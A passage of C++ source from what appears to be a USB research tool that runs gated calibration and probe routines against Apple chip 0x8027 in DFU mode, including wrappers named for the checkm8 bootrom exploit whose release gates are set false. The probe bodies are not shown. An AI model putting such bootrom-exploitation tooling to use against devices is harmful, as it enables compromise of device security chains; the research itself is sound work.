    return t8027_ops3_postlong_reset_standard_status_released();
}

int usbliter8RunT8027Ops3PostlongResetStandardStatus(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostlongResetStandardStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postlong_reset_standard_status_probe();
}

bool usbliter8T8027Ops3PostlongResetSecondStatusReleased() {
    return t8027_ops3_postlong_reset_secondstatus_released();
}

int usbliter8RunT8027Ops3PostlongResetSecondStatus(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostlongResetSecondStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postlong_reset_secondstatus_probe();
}

bool usbliter8T8027Ops3LongIdleSecondStatusPairReleased() {
    return t8027_ops3_longidle_secondstatus_pair_released();
}

int usbliter8RunT8027Ops3LongIdleSecondStatusPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3LongIdleSecondStatusPairReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_longidle_secondstatus_pair_probe();
}

bool usbliter8T8027Ops3Lr1IdleSecondStatusPairReleased() {
    return t8027_ops3_lr1idle_secondstatus_pair_released();
}

int usbliter8RunT8027Ops3Lr1IdleSecondStatusPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3Lr1IdleSecondStatusPairReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_lr1idle_secondstatus_pair_probe();
}

bool usbliter8T8027Ops3PostlockrefStandardStatusReleased() {
    return t8027_ops3_postlockref_standard_status_released();
}

int usbliter8RunT8027Ops3PostlockrefStandardStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostlockrefStandardStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postlockref_standard_status_probe();
}

bool usbliter8T8027Ops3PostlockrefDrainStatusReleased() {
    return t8027_ops3_postlockref_drain_status_released();
}

int usbliter8RunT8027Ops3PostlockrefDrainStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostlockrefDrainStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postlockref_drain_status_probe();
}

bool usbliter8T8027Ops3PostresetStandardStatusReleased() {
    return t8027_ops3_postreset_standard_status_released();
}

int usbliter8RunT8027Ops3PostresetStandardStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostresetStandardStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postreset_standard_status_probe();
}

bool usbliter8T8027Ops3Postlr1StandardStatusReleased() {
    return t8027_ops3_postlr1_standard_status_released();
}

int usbliter8RunT8027Ops3Postlr1StandardStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3Postlr1StandardStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postlr1_standard_status_probe();
}

bool usbliter8T8027Ops3Prelr1ScrubStatusReleased() {
    return t8027_ops3_prelr1_scrub_status_released();
}

int usbliter8RunT8027Ops3Prelr1ScrubStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3Prelr1ScrubStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_prelr1_scrub_status_probe();
}

bool usbliter8T8027Ops3Prelr1ScrubDfuFullStatusReleased() {
    return t8027_ops3_prelr1_scrub_dfufull_status_released();
}

int usbliter8RunT8027Ops3Prelr1ScrubDfuFullStatus(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3Prelr1ScrubDfuFullStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_prelr1_scrub_dfufull_status_probe();
}

bool usbliter8T8027Ops3ClearhaltReplayCalibrationReleased() {
    return t8027_ops3_clearhalt_replay_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltReplayCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltReplayCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_replay_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1CalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Calibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1CalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1ToggleCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_toggle_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1ToggleCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1ToggleCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_toggle_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1RawstatusCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_rawstatus_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1RawstatusCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1RawstatusCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_rawstatus_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1RawdiagCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_rawdiag_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1RawdiagCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1RawdiagCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_rawdiag_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1AllnakCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_allnak_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1AllnakCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1AllnakCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_allnak_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint385CalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint385_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint385Calibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint385CalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint385_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint385DrainCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint385_drain_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint385DrainCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint385DrainCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint385_drain_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint385PostzlpCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint385_postzlp_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint385PostzlpCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint385PostzlpCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint385_postzlp_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint385QuietCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint385_quiet_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint385QuietCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint385QuietCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint385_quiet_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltPrelr1QuietCalibrationReleased() {
    return t8027_ops3_clearhalt_prelr1_quiet_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltPrelr1QuietCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltPrelr1QuietCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_prelr1_quiet_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint193QuietCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint193_quiet_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint193QuietCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint193QuietCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint193_quiet_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint97QuietCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint97_quiet_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint97QuietCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint97QuietCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint97_quiet_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint49QuietCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint49_quiet_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint49QuietCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint49QuietCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint49_quiet_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint49PdmatchedCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint49_pdmatched_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint49PdmatchedCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint49PdmatchedCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint49_pdmatched_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint25PdmatchedCalibrationReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint25_pdmatched_calibration_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint25PdmatchedCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint25PdmatchedCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint25_pdmatched_calibration_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint25IntracontractPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint25_intracontract_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint25IntracontractPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint25IntracontractPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint25_intracontract_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint13IntracontractPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint13_intracontract_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint13IntracontractPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint13IntracontractPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint13_intracontract_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint13ControlfirstPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint13_controlfirst_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint13ControlfirstPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint13ControlfirstPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint13_controlfirst_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint7ControlfirstPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint7_controlfirst_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint7ControlfirstPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint7ControlfirstPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint7_controlfirst_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint4ControlfirstPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint4_controlfirst_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint4ControlfirstPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint4ControlfirstPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint4_controlfirst_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint4PostresetPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint4_postreset_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint4PostresetPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint4PostresetPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint4_postreset_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint4SecondstatusReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint4_secondstatus_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint4Secondstatus(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint4SecondstatusReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint4_secondstatus_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint2ControlfirstPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint2_controlfirst_pair_released();
}

int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint2ControlfirstPair(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint2ControlfirstPairReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint2_controlfirst_pair_probe();
}

bool usbliter8T8027Ops3ClearhaltLr1Checkpoint3ControlfirstPairReleased() {
    return t8027_ops3_clearhalt_lr1_checkpoint3_controlfirst_pair_released();
}
int usbliter8RunT8027Ops3ClearhaltLr1Checkpoint3ControlfirstPair(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3ClearhaltLr1Checkpoint3ControlfirstPairReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_clearhalt_lr1_checkpoint3_controlfirst_pair_probe();
}

bool usbliter8T8027Ops3AllocatorTransportCalibrationReleased() {
    return t8027_ops3_allocator_transport_calibration_released();
}

int usbliter8RunT8027Ops3AllocatorTransportCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027Ops3PoststateDispatchCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027Ops3SourceBindCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

static volatile bool t8027_checkm8_module_release_gate = false;
static volatile uint32_t t8027_checkm8_module_max_phase = 1;

bool usbliter8T8027Checkm8GenerationReleased() {
    return t8027_checkm8_module_release_gate;
}

int usbliter8RunT8027Checkm8Generation(
        UsbLiter8Device &device, uint32_t phase, bool target,
        const DfuGenerationSignature &signature) {
    if (!usbliter8T8027Checkm8GenerationReleased()) return -7;
    if (phase > t8027_checkm8_module_max_phase || target) return -8;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    if (!signature.nonc_present || !signature.snon_present ||
        signature.nonc_length != 64 || signature.snon_length != 40) {
        return -9;
    }
    return t8027_checkm8_generation_probe(
        phase, target, signature.nonc_hash, signature.snon_hash);
}

static volatile bool t8027_checkm8_sparse_owner_module_release_gate = false;

bool usbliter8T8027Checkm8SparseOwnerCalibrationReleased() {
    return t8027_checkm8_sparse_owner_module_release_gate &&
        t8027_checkm8_sparse_owner_calibration_released();
}

int usbliter8RunT8027Checkm8SparseOwnerCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Checkm8SparseOwnerCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_checkm8_sparse_owner_calibration_probe();
}

static volatile bool
t8027_checkm8_sparse_owner_restore_module_release_gate = false;

bool usbliter8T8027Checkm8SparseOwnerRestoreCalibrationReleased() {
    return t8027_checkm8_sparse_owner_restore_module_release_gate &&
        t8027_checkm8_sparse_owner_restore_calibration_released();
}

int usbliter8RunT8027Checkm8SparseOwnerRestoreCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Checkm8SparseOwnerRestoreCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_checkm8_sparse_owner_restore_calibration_probe();
}

static volatile bool t8027_checkm8_reset_only_module_release_gate = false;

bool usbliter8T8027Checkm8ResetOnlyCalibrationReleased() {
    return t8027_checkm8_reset_only_module_release_gate &&
        t8027_checkm8_reset_only_calibration_released();
}

int usbliter8RunT8027Checkm8ResetOnlyCalibration(UsbLiter8Device &device) {
    if (!usbliter8T8027Checkm8ResetOnlyCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_checkm8_reset_only_calibration_probe();
}

int usbliter8RunT8027Ops3CpuSourceBindCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

bool usbliter8T8027Ops3CpuStoreThenServiceCalibrationReleased() {
    return t8027_ops3_cpu_store_then_service_calibration_released();
}

int usbliter8RunT8027Ops3CpuStoreThenServiceCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuStoreThenServiceCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_store_then_service_calibration_probe();
}

bool usbliter8T8027Ops3CpuServiceStoreResignalCalibrationReleased() {
    return t8027_ops3_cpu_service_store_resignal_calibration_released();
}

int usbliter8RunT8027Ops3CpuServiceStoreResignalCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuServiceStoreResignalCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_service_store_resignal_calibration_probe();
}

bool usbliter8T8027Ops3CpuStoreServiceResignalCalibrationReleased() {
    return t8027_ops3_cpu_store_service_resignal_calibration_released();
}

int usbliter8RunT8027Ops3CpuStoreServiceResignalCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuStoreServiceResignalCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_store_service_resignal_calibration_probe();
}

bool usbliter8T8027Ops3CpuDirectParserRearmCalibrationReleased() {
    return t8027_ops3_cpu_direct_parser_rearm_calibration_released();
}

int usbliter8RunT8027Ops3CpuDirectParserRearmCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuDirectParserRearmCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_direct_parser_rearm_calibration_probe();
}

bool usbliter8T8027Ops3CpuDirectParserDualOracleCalibrationReleased() {
    return t8027_ops3_cpu_direct_parser_dual_oracle_calibration_released();
}

int usbliter8RunT8027Ops3CpuDirectParserDualOracleCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuDirectParserDualOracleCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_direct_parser_dual_oracle_calibration_probe();
}

bool usbliter8T8027Ops3CpuAbortZlpPairReleased() {
    return t8027_ops3_cpu_abort_zlp_pair_released();
}

int usbliter8RunT8027Ops3CpuAbortZlpPair(
        UsbLiter8Device &device, bool target) {
    if (!usbliter8T8027Ops3CpuAbortZlpPairReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_abort_zlp_pair_probe(target);
}

bool usbliter8T8027Ops3CpuZlpStatusCalibrationReleased() {
    return t8027_ops3_cpu_zlp_status_calibration_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_calibration_probe();
}

bool usbliter8T8027Ops3CpuZlpStatusPreSlot4InCalibrationReleased() {
    return t8027_ops3_cpu_zlp_status_pre_slot4_in_calibration_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusPreSlot4InCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusPreSlot4InCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_pre_slot4_in_calibration_probe();
}

bool usbliter8T8027Ops3CpuZlpStatusPreSlot4ClearhaltCalibrationReleased() {
    return t8027_ops3_cpu_zlp_status_pre_slot4_clearhalt_calibration_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusPreSlot4ClearhaltCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusPreSlot4ClearhaltCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_pre_slot4_clearhalt_calibration_probe();
}

bool usbliter8T8027Ops3CpuZlpStatusPreSlot4DualInCalibrationReleased() {
    return t8027_ops3_cpu_zlp_status_pre_slot4_dual_in_calibration_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusPreSlot4DualInCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusPreSlot4DualInCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_pre_slot4_dual_in_calibration_probe();
}

bool usbliter8T8027Ops3CpuZlpStatusPostFirstDualInCalibrationReleased() {
    return t8027_ops3_cpu_zlp_status_post_first_dual_in_calibration_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusPostFirstDualInCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusPostFirstDualInCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_post_first_dual_in_calibration_probe();
}

bool usbliter8T8027Ops3CpuZlpStatusPostFirstDelayedDualInCalibrationReleased() {
    return t8027_ops3_cpu_zlp_status_post_first_delayed_dual_in_calibration_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusPostFirstDelayedDualInCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusPostFirstDelayedDualInCalibrationReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_post_first_delayed_dual_in_calibration_probe();
}

bool usbliter8T8027Ops3CpuZlpStatusPostFirstDelayedDualInCorrectedReleased() {
    return t8027_ops3_cpu_zlp_status_post_first_delayed_dual_in_corrected_released();
}

int usbliter8RunT8027Ops3CpuZlpStatusPostFirstDelayedDualInCorrected(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3CpuZlpStatusPostFirstDelayedDualInCorrectedReleased())
        return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_cpu_zlp_status_post_first_delayed_dual_in_corrected_probe();
}

int usbliter8RunT8027Ops3RomDctlDispatchCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

bool usbliter8T8027Ops3RomDctlZlpWakeCalibrationReleased() {
    return t8027_ops3_rom_dctl_zlp_wake_calibration_released();
}

int usbliter8RunT8027Ops3RomDctlZlpWakeCalibration(
        UsbLiter8Device &device, bool target) {
    if (!usbliter8T8027Ops3RomDctlZlpWakeCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_rom_dctl_zlp_wake_calibration_probe(target);
}

bool usbliter8T8027IrqShallMaskServiceCalibrationReleased() {
    return t8027_irq_shall_mask_service_calibration_released();
}

int usbliter8RunT8027IrqShallMaskServiceCalibration(
        UsbLiter8Device &device, bool target) {
    if (!usbliter8T8027IrqShallMaskServiceCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_irq_shall_mask_service_calibration_probe(target);
}

bool usbliter8T8027IrqShallMaskDctlPairReleased() {
    return t8027_irq_shall_mask_dctl_pair_released();
}

int usbliter8RunT8027IrqShallMaskDctlPair(
        UsbLiter8Device &device, bool target) {
    if (!usbliter8T8027IrqShallMaskDctlPairReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_irq_shall_mask_dctl_pair_probe(target);
}

bool usbliter8T8027IrqShallMaskWd1TargetReleased() {
    return t8027_irq_shall_mask_wd1_target_released();
}

int usbliter8RunT8027IrqShallMaskWd1Target(UsbLiter8Device &device) {
    if (!usbliter8T8027IrqShallMaskWd1TargetReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_irq_shall_mask_wd1_target_probe();
}

bool usbliter8T8027IrqShallMaskWd1SuspendReleased() {
    return t8027_irq_shall_mask_wd1_suspend_released();
}

int usbliter8RunT8027IrqShallMaskWd1Suspend(UsbLiter8Device &device) {
    if (!usbliter8T8027IrqShallMaskWd1SuspendReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_irq_shall_mask_wd1_suspend_probe();
}

bool usbliter8T8027Ops3RomReinitDctlCalibrationReleased() {
    return t8027_ops3_rom_reinit_dctl_calibration_released();
}

int usbliter8RunT8027Ops3RomReinitDctlCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3RomReinitDctlCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_rom_reinit_dctl_calibration_probe();
}

bool usbliter8T8027Ops3RomReinitNextirqCalibrationReleased() {
    return t8027_ops3_rom_reinit_nextirq_calibration_released();
}

int usbliter8RunT8027Ops3RomReinitNextirqCalibration(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3RomReinitNextirqCalibrationReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_rom_reinit_nextirq_calibration_probe();
}

int usbliter8RunT8027Ops3PostserviceRomDctlCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

